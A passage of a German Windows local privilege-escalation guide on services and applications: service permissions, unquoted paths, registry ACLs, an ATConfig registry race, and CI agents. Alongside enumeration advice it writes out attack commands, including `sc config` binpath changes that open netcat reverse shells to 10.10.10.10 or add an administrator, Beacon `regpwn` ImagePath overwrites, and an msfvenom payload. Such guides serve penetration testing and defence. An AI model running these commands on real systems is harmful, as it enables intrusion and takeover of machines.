Bei einem NSClient++-Überwachungsagenten ist eine lesbare `nsclient.ini` ein **Hinweis für die Konfigurationsprüfung**: Sie kann Webanmeldedaten enthalten, während `boot.ini` die Konfiguration an einen anderen Speicherort umleiten kann. Prüfen Sie das tatsächliche Dienstkonto, den WEB-Listener und die Zugriffsrichtlinie sowie, ob die authentifizierte Rolle Einstellungen oder Skripts ändern kann. Eine privilegierte Ausführung erfordert zusätzlich `CheckExternalScripts` (oder einen anderen aktivierten Ausführungspfad), ein wirksames Recht zum Registrieren oder Ändern eines Befehls sowie einen Auslöser, der ihn unter der Dienstidentität ausführt. Ein ausschließlich an die Loopback-Schnittstelle gebundener Listener kann für einen lokalen Benutzer dennoch erreichbar sein; der Dateipfad, das Passwort oder der Listener allein weisen diese Rechte jedoch nicht nach. Prüfen Sie Metadaten und Berechtigungen, ohne Geheimnisse anzuzeigen oder während der passiven Aufzählung die Web-API aufzurufen. Siehe [Dateiaufbau von NSClient++](https://nsclient.org/docs/concepts/file-layout/), [Sicherheitshinweise zu Web und Skripts](https://nsclient.org/docs/setup/securing/) und [Konfiguration externer Skripts](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Bei einem Dienst, dessen `ImagePath` auf `nssm.exe` verweist, prüfen Sie das tatsächliche Ausführungskonto des Dienstes und seinen `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`-Wert: [NSSM speichert dort die untergeordnete Anwendung](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), während `AppDirectory` das konfigurierte Arbeitsverzeichnis ist. Prüfen Sie die ACLs der untergeordneten ausführbaren Datei und ihrer übergeordneten Verzeichnisse, bevor Sie die Berechtigungen des Wrappers als vollständige Dienstgrenze betrachten. Ein lokaler WCF- oder SOAP-Endpunkt, den dieser untergeordnete Prozess bereitstellt, ist ein gesonderter Prüfhinweis: Vergewissern Sie sich, dass der Benutzer mit geringeren Berechtigungen den Listener erreichen kann, der konkrete Vorgang seine Eingabe akzeptiert und der untergeordnete Dienstprozess den unsicheren Vorgang mit einer höher privilegierten Identität ausführt. Das Dienstkonto, eine Endpunkt-URL oder ein beschreibbarer Pfad allein beweisen keine Rechteausweitung; rufen Sie während der passiven Aufzählung keine Dienstvorgänge auf.

Verfolgen Sie bei einem benutzerdefinierten WCF-Vorgang eine vom Aufrufer kontrollierte Zeichenfolge bis in eine PowerShell-Runspace. [`Pipeline.Commands.AddScript` fügt Skripttext hinzu](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), und [`Pipeline.Invoke` führt die Pipeline aus](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Ein [`netTcpBinding` mit Windows-Transportanmeldedaten](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) authentifiziert den Client, doch die Berechtigung zum Aufrufen dieses **konkreten** Vorgangs und die effektive Identität der Runspace müssen gesondert geprüft werden. Ein Pfad von einer Eingabe eines Benutzers mit geringeren Berechtigungen zu `AddScript` unter einer höher privilegierten Dienstidentität stellt eine Grenze für die Codeausführung dar; ein lauschender Port, ein authentifizierter Client oder eine ungenutzte Methode in einer nicht zugehörigen Assembly allein ist kein Nachweis. Prüfen Sie den bereitgestellten Dienst sowie Vertrag, Autorisierung und Identitätswechsel-Einstellungen statisch, ohne den Endpunkt während der Aufzählung aufzurufen.

Diensttrigger ermöglichen es Windows, einen Dienst bei bestimmten Ereignissen zu starten (Aktivität an benannten Pipes/RPC-Endpunkten, ETW-Ereignisse, IP-Verfügbarkeit, Geräteanschluss, GPO-Aktualisierung usw.). Auch ohne SERVICE_START-Berechtigungen lassen sich privilegierte Dienste häufig durch Auslösen ihrer Trigger starten. Techniken zur Aufzählung und Aktivierung finden Sie hier:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Diagnosesammlerdienst von Visual Studio

Visual Studio-Installationen mit C/C++-Tools können `VSStandardCollectorService150` enthalten, einen Diagnosedienst, der für die Ausführung als `LocalSystem` konfiguriert ist. Bei [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) wurde ein Race zwischen einer Junction und einem Object-Manager-Link verwendet, um eine DACL-Zurücksetzung für einen Dienst umzuleiten. Für die demonstrierte Rechteausweitung waren außerdem ein nutzbarer MSI-Reparaturpfad des Visual Studio Setup WMI Providers und sein `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`-Ziel erforderlich. Die Komponente wurde im Januar 2024 korrigiert.

Für eine passive erste Prüfung sollten Sie das Konto und den Binärpfad dieses einen Dienstes untersuchen, prüfen, ob der Pfad des Setup-WMI-Compilers existiert, und den Patchstatus der installierten Komponente verifizieren. Ein Diensteintrag, eine Visual-Studio-Produktversion oder eine Compilerdatei allein belegt nicht, dass der Host verwundbar ist. Für die Untersuchung muss der Dienst weder gestartet noch eine Reparatur ausgeführt werden.

Liste der Dienste abrufen:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Berechtigungen

Mit **sc** können Sie Informationen zu einem Dienst abrufen.

```bash
sc qc <service_name>
```

Es wird empfohlen, die Binärdatei **accesschk** von _Sysinternals_ zu verwenden, um die erforderliche Berechtigungsstufe für jeden Dienst zu prüfen.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Es wird empfohlen zu prüfen, ob „Authentifizierte Benutzer“ einen Dienst ändern können:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Hier können Sie accesschk.exe für XP herunterladen](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Dienst aktivieren

Wenn dieser Fehler auftritt (zum Beispiel bei SSDPSRV):

_Systemfehler 1058 ist aufgetreten._\
_Der Dienst kann nicht gestartet werden, entweder weil er deaktiviert ist oder weil ihm keine aktivierten Geräte zugeordnet sind._

Sie können ihn aktivieren mit

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Beachten Sie, dass der Dienst upnphost von SSDPSRV abhängig ist (unter XP SP1).**

**Ein weiterer Workaround** für dieses Problem ist die Ausführung von:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Binärpfad des Dienstes ändern**

Wenn die Gruppe „Authentifizierte Benutzer“ über **SERVICE_ALL_ACCESS** für einen Dienst verfügt, lässt sich dessen ausführbare Binärdatei ändern. Zum Ändern und Ausführen von **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Dienst neu starten

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Eine Rechteausweitung ist über verschiedene Berechtigungen möglich:

- **SERVICE_CHANGE_CONFIG**: Ermöglicht die Neukonfiguration der Dienstbinärdatei.
- **WRITE_DAC**: Ermöglicht die Neukonfiguration von Berechtigungen und damit das Ändern von Dienstkonfigurationen.
- **WRITE_OWNER**: Ermöglicht die Übernahme des Besitzes und die Neugestaltung von Berechtigungen.
- **GENERIC_WRITE**: Verleiht ebenfalls die Möglichkeit, Dienstkonfigurationen zu ändern.
- **GENERIC_ALL**: Verleiht außerdem die Möglichkeit, Dienstkonfigurationen zu ändern.

Zur Erkennung und Ausnutzung dieser Sicherheitslücke kann _exploit/windows/local/service_permissions_ verwendet werden.

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Schwache Berechtigungen für Dienstbinärdateien

Wenn ein Dienst als **`LocalSystem`**, **`LocalService`**, **`NetworkService`** oder unter einem privilegierten Domänenkonto ausgeführt wird, aber **Benutzer mit geringen Berechtigungen die EXE-Datei des Dienstes oder deren übergeordneten Ordner ändern können**, kann der Dienst häufig gekapert werden, indem **die Binärdatei ersetzt und der Dienst neu gestartet wird**.

**Prüfen Sie, ob Sie die von einem Dienst ausgeführte Binärdatei ändern können** oder ob Sie **Schreibberechtigungen für den Ordner** haben, in dem sich die Binärdatei befindet ([**DLL-Hijacking**](dll-hijacking/index.html)).\
Mit **wmic** (nicht in system32) können Sie alle von einem Dienst ausgeführten Binärdateien ermitteln und Ihre Berechtigungen mit **icacls** prüfen:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Sie können auch **sc** und **icacls** verwenden:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Achten Sie auf gefährliche ACLs für **`Everyone`**, **`BUILTIN\Users`** oder **`Authenticated Users`**, insbesondere auf **`(F)`**, **`(M)`**, oder **`(W)`** für die ausführbare Datei des Dienstes oder das Verzeichnis, in dem sie sich befindet. Ein praktischer Ablauf für den Missbrauch:<sup>[[27]](#references)</sup>

1. Das Dienstkonto und den Pfad zur ausführbaren Datei mit `sc qc <service_name>` bestätigen.
2. Mit `icacls <path>` prüfen, ob die Binärdatei beschreibbar ist.
3. Die Dienstbinärdatei durch eine Nutzlast oder eine gültige schädliche Dienstbinärdatei ersetzen.
4. Den Dienst mit `sc stop <service_name> && sc start <service_name>` neu starten (oder einen Neustart bzw. einen Dienstauslöser abwarten).

Nützliche automatisierte Prüfungen:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Wenn ein normaler Benutzer den Dienst nicht neu starten kann, prüfen Sie, ob er beim Systemstart automatisch gestartet wird, eine Fehleraktion zum erneuten Starten eingerichtet ist oder er indirekt durch die Anwendung ausgelöst werden kann, die ihn verwendet.

Eine beschreibbare Dienst-EXE kann weiterhin durch den laufenden Prozess gesperrt sein. Wenn ein **.NET Framework-Dienst** über eine beschreibbare benachbarte `<service>.exe.config` verfügt, kann eine fehlerhafte Konfiguration dazu führen, dass die CLR beim nächsten Neustart fehlschlägt und die EXE freigibt, bevor `Main()` ausgeführt wird. Sobald der Prozess beendet ist, kann die Binärdatei ersetzt werden; die Ausführung hängt weiterhin davon ab, dass der Dienst anschließend gestartet wird. Dies ist eine Alternative zum [Hijacking der AppDomainManager-Konfiguration](dll-hijacking/index.html), bei dem die beschreibbare Konfiguration verwendet wird, ohne die EXE zu ersetzen. Zum Ersetzen der Binärdatei ist außerdem Schreibzugriff auf die EXE erforderlich, und eine verwaltete Ersatzdatei benötigt eine gültige Konfiguration, um zu starten.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Änderungsberechtigungen für die Dienstregistrierung

Sie sollten prüfen, ob Sie eine Dienstregistrierung ändern können.\
Sie können Ihre **Berechtigungen** für eine Dienst-**Registrierung** wie folgt **prüfen** :

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Der ursprüngliche Berechtigungstest lautete:

Es sollte geprüft werden, ob **Authenticated Users** oder **NT AUTHORITY\INTERACTIVE** über `FullControl`-Berechtigungen verfügen. In diesem Fall kann die vom Dienst ausgeführte Binärdatei geändert werden.

Prüfen Sie, ob **Authentifizierte Benutzer** oder **NT AUTHORITY\INTERACTIVE** über Schreibberechtigungen für einen bestimmten Dienstschlüssel in der Registrierung verfügen. Ein ACL-Eintrag allein belegt keinen effektiven Zugriff: Verweigerungseinträge, das aktuelle Token und geerbte Berechtigungen sind ebenfalls relevant. Berechtigungen für Registrierungsschlüssel sind unabhängig von den Rechten `SERVICE_CHANGE_CONFIG` und `SERVICE_START` des Dienstobjekts. Für eine Rechteausweitung sind außerdem ein nutzbares Dienstkonfigurationsfeld, eine Möglichkeit zum Starten des Diensts und eine Dienstidentität mit höheren Berechtigungen erforderlich. Siehe Microsofts Referenzen zu [Rechten für Registrierungsschlüssel](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) und [Zugriffsrechten für Dienste](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

So ändern Sie den Pfad der ausgeführten Binärdatei:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Wettlaufbedingung mit Registrierungssoftlink zum Schreiben beliebiger HKLM-Werte (ATConfig)

Einige Windows-Barrierefreiheitsfunktionen erstellen benutzerspezifische **ATConfig** -Schlüssel, die später von einem **SYSTEM** -Prozess in einen HKLM-Sitzungsschlüssel kopiert werden. Eine **Wettlaufbedingung mit einem symbolischen Link in der Registrierung** kann diesen privilegierten Schreibvorgang auf **einen beliebigen HKLM-Pfad** umleiten und so eine Möglichkeit zum beliebigen **Schreiben von Werten** in HKLM schaffen.<sup>[[18]](#references)</sup>

Schlüsselpfade (Beispiel: Bildschirmtastatur `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` listet installierte Barrierefreiheitsfunktionen auf.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` speichert benutzergesteuerte Konfiguration.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` wird beim Anmelden oder beim Wechsel zum sicheren Desktop erstellt und kann vom Benutzer beschrieben werden.

Ablauf des Missbrauchs (CVE-2026-24291 / ATConfig):

1. Füllen Sie den Wert in **HKCU ATConfig** , der von SYSTEM geschrieben werden soll.
2. Lösen Sie das Kopieren auf den sicheren Desktop aus (z. B. mit **LockWorkstation**); dadurch wird der AT-Broker-Ablauf gestartet.
3. **Gewinnen Sie den Wettlauf** , indem Sie eine **Oplock-Sperre** auf `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` setzen; sobald die Oplock-Sperre ausgelöst wird, ersetzen Sie den **HKLM-Sitzungs-ATConfig** -Schlüssel durch einen **Registrierungslink** auf ein geschütztes HKLM-Ziel.
4. SYSTEM schreibt den vom Angreifer gewählten Wert in den umgeleiteten HKLM-Pfad.

Sobald Sie beliebige Werte in HKLM schreiben können, nutzen Sie dies zur lokalen Rechteausweitung, indem Sie Dienstkonfigurationswerte überschreiben:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/Befehlszeile)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Wählen Sie einen Dienst, den ein normaler Benutzer starten kann (z. B. **`msiserver`**), und starten Sie ihn nach dem Schreibvorgang. **Hinweis:** Die öffentlich verfügbare Exploit-Implementierung **sperrt den Arbeitsplatz** als Teil der Wettlaufbedingung.

Beispieltools (RegPwn BOF / eigenständige Version):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>AppendData-/AddSubdirectory-Berechtigungen für die Dienstregistrierung

Wenn Sie über diese Berechtigung für eine Registrierung verfügen, bedeutet das, dass **Sie daraus Unterschlüssel erstellen können**. Bei Windows-Diensten **reicht das aus, um beliebigen Code auszuführen:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Nicht in Anführungszeichen gesetzte Dienstpfade

Wenn der Pfad zu einer ausführbaren Datei nicht in Anführungszeichen steht, versucht Windows, jeden Pfadteil bis zu einem Leerzeichen auszuführen.

Beim Pfad `C:\Program Files\Some Folder\Service.exe` versucht Windows beispielsweise, Folgendes auszuführen:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Alle nicht in Anführungszeichen gesetzten Dienstpfade auflisten, mit Ausnahme der Pfade von integrierten Windows-Diensten:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Sie können diese Sicherheitslücke erkennen und ausnutzen** mit Metasploit: `exploit/windows/local/trusted\_service\_path` Mit Metasploit können Sie manuell eine Dienstbinärdatei erstellen:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Wiederherstellungsaktionen

Windows ermöglicht es Benutzern, Aktionen festzulegen, die ausgeführt werden sollen, wenn ein Dienst ausfällt. Diese Funktion kann so konfiguriert werden, dass sie auf eine Binärdatei verweist. Wenn diese Binärdatei ersetzt werden kann, ist möglicherweise eine Rechteausweitung möglich. Weitere Informationen finden Sie in der [offiziellen Dokumentation](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Skripte als Ziele geplanter Aufgaben

Prüfen Sie bei einer aktivierten Aufgabe, die `cmd.exe /c` mit einer `.bat`- oder `.cmd`-Datei ausführt, sowohl das im **Aktionsargument** angegebene Skript als auch `cmd.exe`. Dasselbe gilt für das explizite Dateiargument eines Interpreters, etwa PowerShell `-File`. Wenn eine geplante Batchdatei einen wörtlichen PowerShell-Aufruf von `-File` enthält, prüfen Sie auch die ACL des referenzierten Skripts; Variablen, Bedingungen und die Verkettung von Shell-Befehlen müssen manuell nachvollzogen werden. Ein vom aufrufenden Benutzer beschreibbares Skript oder übergeordnetes Verzeichnis ist nur dann ein Ansatzpunkt für eine kontoübergreifende Ausführung, wenn sich das konfigurierte Aufgabenprinzipal vom Aufrufer unterscheidet und die Aufgabe tatsächlich diese Aktion erreicht. Eine ACL, die nur das Anhängen erlaubt, kann bei Skripten relevant sein, aber ein vorheriges `exit` oder ein anderer Kontrollfluss kann dazu führen, dass angehängte Zeilen nicht ausgeführt werden. Prüfen Sie die effektiven ACLs, den [Ausführungskontext der Aufgabe](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), das Arbeitsverzeichnis, den Auslöser und die Richtlinie zur Anwendungskontrolle, bevor Sie eine Rechteausweitung behaupten. Die Bestandsaufnahme sollte weder das Skript ändern noch die Aufgabe starten.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Benannte Streams in zugänglichen Dateien

Unter NTFS kann eine lesbare Datei einen benannten `:$DATA`-Stream enthalten, dessen Inhalt in einer gewöhnlichen Verzeichnisauflistung nicht angezeigt wird. Prüfen Sie bei einer kleinen, relevanten Auswahl zugänglicher Sicherungs- oder Konfigurationsdateien zunächst die **Namen und Größen** der Streams, bevor Sie Inhalte öffnen; Windows stellt sie über [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) bereit, und PowerShell über [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Ein Streamname, der auf ein Geheimnis hindeutet, ist lediglich ein Ansatzpunkt. Prüfen Sie die effektiven Leseberechtigungen der Datei, die Unterstützung von Streams durch das Dateisystem, ob der Stream verwendbare Anmeldedaten enthält und für welches Konto sie tatsächlich gültig sind. Vermeiden Sie bei der routinemäßigen Aufzählung rekursive Stream-Scans und die Ausgabe von Stream-Inhalten.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Geplante Hilfsprogramm-Eingaben des Windows Driver Kit

Das optionale Windows Driver Kit enthält `StandaloneRunner.exe`, das im Ausführungsverzeichnis die Dateien `command.txt`, `reboot.rsf` und die Projektdatei `working\rsf.rsf` einlesen kann. Eine geplante Aufgabe oder ein Dienst, der dieses Hilfsprogramm mit einem privilegierten Konto startet, kann dazu führen, dass Schreibzugriff mit niedrigen Berechtigungen auf diese Eingabedateien die Ausführung von Befehlen im Kontext dieses Kontos ermöglicht – selbst wenn die ausführbare Datei des Hilfsprogramms geschützt ist. Bestätigen Sie, welcher privilegierte Prozess die Dateien verwendet und dass **beide** Begleitdateien erstellt oder geändert werden können; das Auffinden des Hilfsprogramms allein reicht nicht aus.

Prüfen Sie bei einer geplanten Aufgabe deren Aktionseigenschaft [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) sowie die ACLs der beiden Pfade zu den Begleitdateien. Gibt die Aufgabe kein Arbeitsverzeichnis an, ist das Verzeichnis der ausführbaren Datei lediglich ein Ansatzpunkt, der überprüft werden muss – kein Beweis dafür, wo die Aufgabe ihre Eingaben einliest. Auch die Voraussetzung für die Projektarbeitsdatei muss erfüllt sein. Prüfen Sie das tatsächlich verwendete Aufgabenprinzipal, anstatt davon auszugehen, dass die Aufgabe als SYSTEM ausgeführt wird.

## <span class="translation-source-anchor" id="applications"></span>Anwendungen

### <span class="translation-source-anchor" id="installed-applications"></span>Installierte Anwendungen

Prüfen Sie die **Berechtigungen der Binärdateien** (möglicherweise können Sie eine davon überschreiben und Ihre Berechtigungen erweitern) und der **Ordner** ([DLL-Hijacking](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Reparaturpfad des Checkmk-Windows-Agenten

[CVE-2024-0670](https://checkmk.com/werk/16361) betrifft ältere Checkmk-Windows-Agenten, die Befehlsdateien in `C:\Windows\Temp` schrieben und anschließend eine bereits vorhandene, schreibgeschützte Datei ausführten, wenn das Ersetzen fehlschlug. Der Hersteller hat das Problem in den Versionen 2.1.0p40, 2.2.0p23, 2.3.0b1 und 2.4.0b1 behoben. Prüfen Sie die vollständige installierte Patch-Version und ob der betroffene Agentenvorgang ausgeführt werden kann; eine bloße Angabe des Versionszweigs wie `2.1` belegt nicht, dass das System betroffen ist. Bei der Erfassung können Version, Dienststatus und Temp-Berechtigungen geprüft werden, ohne Dateien zu erstellen oder Agentenbefehle auszulösen.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Überprüfung des SAML-Dienstes von ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) betraf ADSelfService-Plus-Build 6210 und ältere Versionen; der Hersteller hat das Problem in Build 6211 behoben. Der Hinweis ist nur relevant, wenn SAML-SSO **aktiviert ist oder war** . Ein Eintrag für ein installiertes Produkt oder ein Dienstpfad ist daher ein Ansatzpunkt, kein Nachweis einer Sicherheitslücke: Prüfen Sie den genauen Build, den Verlauf der SAML-Konfiguration, die Netzwerkerreichbarkeit des Dienstes und das Konto, unter dem er ausgeführt wird. Die Codeausführung über den Dienst übernimmt die Berechtigungen dieses Kontos; eine Ausführung mit SYSTEM-Rechten setzt eine Instanz voraus, die als SYSTEM läuft. Eine lesbare Datei `OfflineBackup_*.ezip` im Sicherungsverzeichnis des Produkts ist ein separater Hinweis auf eine verschlüsselte Sicherung, aber kein Beleg für verwendbare Anmeldedaten oder diese SAML-Schwachstelle. Dokumentieren Sie Pfad und Zugriffsrechte, ohne die Datei bei der routinemäßigen Erfassung zu entpacken.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins-Controller und Grenzen von Domänenkonten

Unterscheiden Sie auf einem Windows-Jenkins-Controller zwischen der Berechtigung, einen Job zu erstellen oder zu konfigurieren, und der Berechtigung, ihn zu starten: [Jenkins dokumentiert diese als separate Berechtigungen `Job/Create`, `Job/Configure` und `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Ein konfigurierter Zeitplan oder ein Remote-Auslöser kann einen weiteren Build-Pfad bieten. Bestätigen Sie jedoch, dass er aktiviert ist und der Build tatsächlich ausgeführt wird. Die Ausführung erfolgt mit der Identität des Controllers oder des ausgewählten Agents; gespeicherte Anmeldedaten sind nur verwendbar, wenn der Job auf deren Geltungsbereich zugreifen kann. Prüfen Sie außerdem den Zugriff auf die Metadaten in `JENKINS_HOME`: Jenkins speichert Anmeldedaten und Verschlüsselungsschlüssel in `credentials.xml`, `secrets/hudson.util.Secret` und `secrets/master.key` ([Jenkins-Geheimnisspeicherung](https://www.jenkins.io/doc/developer/security/secrets/)). Ihre bloße Existenz gibt kein Passwort preis. Überprüfen Sie den **Lesezugriff auf die erforderlichen Dateien** und einen davon unabhängigen Pfad zur Wiederverwendung von Konten, ohne Geheimnisse in gemeinsam genutzten Ausgaben auszugeben. Wenn dieses Konto über Schreibrechte auf `scriptPath` des AD-Benutzerobjekts verfügt, bestätigen Sie einen beschreibbaren Skriptpfad und einen tatsächlichen Anmelde- oder geplanten Prozess, der als Zielbenutzer ausgeführt wird, bevor Sie dies als Ausführung im Kontext eines anderen Benutzers einstufen. Weitere Gruppensteuerung setzt separat verifizierte effektive AD-Rechte voraus.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identität eines selbst gehosteten Agents in Azure Pipelines

Bei einem Azure DevOps Server- oder Azure-Pipelines-Projekt muss die Berechtigung zum **Erstellen oder Bearbeiten** einer Pipeline von der Berechtigung zu deren **Einreihung** und zur Verwendung des ausgewählten Agent-Pools unterschieden werden; [Microsoft dokumentiert Pipelineberechtigungen](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) und [Poolautorisierungen](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) unabhängig voneinander. Wenn ein Konto mit geringeren Rechten einen Skriptschritt übermitteln und diese Pipeline auf einem selbst gehosteten Windows-Agent ausführen kann, wird der Schritt als [konfiguriertes Betriebssystemkonto des Agents](https://learn.microsoft.com/azure/devops/pipelines/agents/agents) ausgeführt. Bevor Sie einen Wechsel in den Kontext eines anderen Benutzers oder SYSTEM behaupten, überprüfen Sie die genaue Pipeline, Einschränkungen für Branches/Ressourcen, den autorisierten Pool, den ausführbaren Job und die Dienstidentität des Agents. Ein installierter Agent, eine Projektrolle oder Schreibzugriff auf ein Repository allein sind lediglich ein Ansatzpunkt. Prüfen Sie Berechtigungen und lokale Dienstmetadaten, ohne während der passiven Enumeration einen Build zu starten.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Anmeldedaten von Microsoft Entra Connect Sync

